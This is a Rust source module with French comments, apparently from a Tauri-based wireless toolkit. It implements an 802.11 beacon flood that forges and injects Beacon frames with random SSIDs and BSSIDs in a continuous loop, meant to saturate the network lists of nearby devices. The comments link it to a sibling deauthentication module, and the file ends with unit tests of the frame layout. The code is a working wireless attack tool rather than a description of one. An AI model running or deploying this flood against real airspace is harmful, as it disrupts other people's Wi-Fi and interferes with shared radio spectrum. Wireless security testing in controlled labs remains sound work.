//! F4 (volet actif) — beacon flood (« SSID aléatoires », équivalent `mdk4 b`).
//!
//! `mdk4` est installé mais **inutilisable tel quel** sur ce build nexmon (injection
//! standard libpcap/nl80211 KO, docs/jalon0-validation.md §V2). Débloqué par la primitive
//! d'injection native ([`crate::inject`], prouvée via `deauth.rs`) : on forge et émet
//! nous-mêmes des trames Beacon avec un SSID et un BSSID aléatoires à chaque tour, saturant
//! les listes de réseaux à proximité (brouillage/diagnostic, pas une attaque sur une cible
//! précise — même registre que `deauth.rs`, mêmes garde-fous de structure).
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::sync::{Arc, Mutex};
use std::thread;
use std::time::{Duration, SystemTime, UNIX_EPOCH};

use tauri::{AppHandle, Emitter};

use crate::inject;

static RUNNING: Mutex<Option<Arc<AtomicBool>>> = Mutex::new(None);
static SENT: AtomicU64 = AtomicU64::new(0);

/// Générateur pseudo-aléatoire minimal (xorshift64) : pas un besoin cryptographique, juste
/// varier SSID/BSSID à chaque trame sans dépendance externe (cf. `inject::base64`).
struct Rng(u64);

impl Rng {
    fn seeded() -> Self {
        let nanos = SystemTime::now().duration_since(UNIX_EPOCH).map(|d| d.as_nanos()).unwrap_or(1);
        Self((nanos as u64) | 1)
    }

    fn next(&mut self) -> u64 {
        let mut x = self.0;
        x ^= x << 13;
        x ^= x >> 7;
        x ^= x << 17;
        self.0 = x;
        x
    }

    fn mac(&mut self) -> [u8; 6] {
        let bytes = self.next().to_le_bytes();
        [0x02, bytes[1], bytes[2], bytes[3], bytes[4], bytes[5]] // bit localement administré
    }

    /// SSID aléatoire imprimable, 8 caractères (lettres/chiffres).
    fn ssid(&mut self) -> String {
        const CHARS: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789";
        let n = self.next();
        (0..8).map(|i| CHARS[((n >> (i * 6)) as usize) % CHARS.len()] as char).collect()
    }
}

/// Trame 802.11 Beacon minimale : capability ESS, SSID/débits/canal tagués.
fn beacon_frame(bssid: [u8; 6], ssid: &str, channel: u32) -> Vec<u8> {
    let mut f = vec![0x80, 0x00, 0x00, 0x00]; // FC (Beacon, mgmt) + duration
    f.extend_from_slice(&[0xff; 6]); // Addr1 = broadcast
    f.extend_from_slice(&bssid); // Addr2
    f.extend_from_slice(&bssid); // Addr3 (BSSID)
    f.extend_from_slice(&[0x00, 0x00]); // seq ctrl
    f.extend_from_slice(&[0u8; 8]); // timestamp (laissé à 0 : accepté par tout analyseur)
    f.extend_from_slice(&100u16.to_le_bytes()); // beacon interval (TU)
    f.extend_from_slice(&0x0001u16.to_le_bytes()); // capability info : ESS

    let ssid_bytes = ssid.as_bytes();
    f.push(0x00); // tag SSID
    f.push(ssid_bytes.len() as u8);
    f.extend_from_slice(ssid_bytes);

    f.push(0x01); // tag Supported Rates
    f.push(4);
    f.extend_from_slice(&[0x82, 0x84, 0x8b, 0x96]); // 1,2,5.5,11 Mbps (basic)

    f.push(0x03); // tag DS Parameter Set
    f.push(1);
    f.push(channel.clamp(1, 165) as u8);
    f
}

/// Démarre le flood (idempotent). Un nouveau SSID/BSSID aléatoire à chaque trame émise.
pub fn start(app: AppHandle, channel: u32) -> Result<(), String> {
    {
        let guard = RUNNING.lock().map_err(|_| "verrou empoisonné")?;
        if guard.is_some() {
            return Err("un beacon flood est déjà en cours".to_owned());
        }
    }
    crate::monitor::on(channel)?;

    let running = Arc::new(AtomicBool::new(true));
    SENT.store(0, Ordering::Relaxed);
    if let Ok(mut guard) = RUNNING.lock() {
        *guard = Some(running.clone());
    }
    thread::spawn(move || {
        let mut rng = Rng::seeded();
        while running.load(Ordering::Relaxed) {
            for _ in 0..8 {
                if !running.load(Ordering::Relaxed) {
                    break;
                }
                let bssid = rng.mac();
                let ssid = rng.ssid();
                let frame = [inject::radiotap(0x02), beacon_frame(bssid, &ssid, channel)].concat();
                let _ = inject::send(&frame); // flood best-effort, comme deauth::start
                SENT.fetch_add(1, Ordering::Relaxed);
            }
            let _ = app.emit("nsdeck-beaconflood", serde_json::json!({ "sent": SENT.load(Ordering::Relaxed) }));
            thread::sleep(Duration::from_millis(150));
        }
    });
    Ok(())
}

pub fn stop() {
    if let Ok(mut guard) = RUNNING.lock() {
        if let Some(running) = guard.take() {
            running.store(false, Ordering::Relaxed);
        }
    }
}

pub fn active() -> bool {
    RUNNING.lock().map(|g| g.is_some()).unwrap_or(false)
}

#[tauri::command]
pub async fn beaconflood_start(app: AppHandle, channel: u32) -> Result<(), String> {
    tauri::async_runtime::spawn_blocking(move || start(app, channel)).await.map_err(|error| error.to_string())?
}

#[tauri::command]
pub fn beaconflood_stop() {
    stop();
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn beacon_frame_layout() {
        let f = beacon_frame([1, 2, 3, 4, 5, 6], "LabSSID", 6);
        assert_eq!(&f[0..4], &[0x80, 0x00, 0x00, 0x00]);
        assert_eq!(&f[4..10], &[0xff; 6]); // Addr1 broadcast
        assert_eq!(&f[10..16], &[1, 2, 3, 4, 5, 6]); // Addr2
        assert_eq!(&f[16..22], &[1, 2, 3, 4, 5, 6]); // Addr3 = BSSID
        assert_eq!(u16::from_le_bytes([f[32], f[33]]), 100); // beacon interval, après timestamp(8)
        assert_eq!(u16::from_le_bytes([f[34], f[35]]), 0x0001); // capability ESS
        assert_eq!(f[36], 0x00); // tag SSID
        assert_eq!(f[37], 7);
        assert_eq!(&f[38..45], b"LabSSID");
    }

    #[test]
    fn beacon_frame_encodes_channel_in_ds_tag() {
        let f = beacon_frame([0; 6], "X", 11);
        let ds_tag_offset = f.len() - 3; // dernier tag ajouté (DS Parameter Set, 3 octets)
        assert_eq!(f[ds_tag_offset], 0x03);
        assert_eq!(f[ds_tag_offset + 1], 1);
        assert_eq!(f[ds_tag_offset + 2], 11);
    }

    #[test]
    fn rng_ssid_is_printable_ascii_of_fixed_length() {
        let mut rng = Rng(0xDEADBEEFCAFEu64 | 1);
        let ssid = rng.ssid();
        assert_eq!(ssid.len(), 8);
        assert!(ssid.chars().all(|c| c.is_ascii_alphanumeric()));
    }

    #[test]
    fn rng_mac_is_locally_administered() {
        let mut rng = Rng::seeded();
        let mac = rng.mac();
        assert_eq!(mac[0] & 0x02, 0x02);
    }
}
